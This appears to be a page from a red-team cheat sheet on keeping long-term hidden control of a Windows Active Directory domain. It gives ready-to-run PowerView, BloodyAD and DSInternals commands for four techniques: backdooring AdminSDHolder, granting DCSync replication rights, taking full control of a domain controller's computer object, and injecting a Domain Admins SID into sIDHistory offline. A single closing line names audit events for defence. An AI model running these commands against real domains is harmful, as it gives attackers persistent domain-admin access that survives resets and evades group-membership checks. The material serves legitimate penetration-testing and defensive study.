# ACL & Directory Persistence

Directory-level persistence mechanisms survive DC reboots and `krbtgt` resets by modifying AD object permissions or attributes.

---

## 1. `AdminSDHolder` & SDProp

Every 60 minutes, the **SDProp** process on the PDC Emulator overwrites the ACL of every protected account (`adminCount = 1`: Domain Admins, Enterprise Admins, Schema Admins, Account Operators) with the ACL of `CN=AdminSDHolder,CN=System,<BASE_DN>`.

```powershell
# Grant rights on AdminSDHolder template (re-propagated every 60 minutes)
Add-DomainObjectAcl -TargetIdentity "CN=AdminSDHolder,CN=System,<BASE_DN>" -PrincipalIdentity '<USER>' -Rights All

# Manually trigger SDProp (must run as DA on PDC Emulator)
Invoke-ADSDPropagation
```

---

## 2. DCSync ACL Persistence

Grant `DS-Replication-Get-Changes` and `DS-Replication-Get-Changes-All` on the Domain Head to a standard account.

{% tabs %}
{% tab title="Windows (PowerView)" %}
```powershell
Add-DomainObjectAcl -TargetIdentity "<BASE_DN>" -PrincipalIdentity '<USER>' -Rights DCSync
```
{% endtab %}
{% tab title="Linux (BloodyAD)" %}
```bash
bloodyAD -d <DOMAIN> -u '<USER>' -p '<PASSWORD>' --host <DC_IP> add dcsync '<TARGET_USER>'
```
{% endtab %}
{% endtabs %}

---

## 3. DC Computer Object DACL Modification

Granting `GenericAll` / `WriteDacl` on the Domain Controller's computer object allows password resets or RBCD takeover against the DC itself:

```powershell
Add-DomainObjectAcl -TargetIdentity "<DC_NAME>" -PrincipalIdentity '<USER>' -Rights All
```

---

## 4. `SIDHistory` Injection (`ntds.dit`)

Offline modification of a user's `sIDHistory` attribute (requires stopping the `ntds` service on a DC) preserves Domain Admins (`-512`) rights without showing up in the `Domain Admins` group membership.

```powershell
Stop-Service -Name ntds -Force
Add-ADDBSidHistory -SamAccountName '<USER>' -SidHistory '<DOMAIN_SID>-512' -DatabasePath C:\Windows\NTDS\ntds.dit
Start-Service -Name ntds
```

**Defense:** Audit Event ID **`5136`** on `AdminSDHolder` and the Domain Head, and regularly compare `sIDHistory` and replication ACEs against a clean baseline.

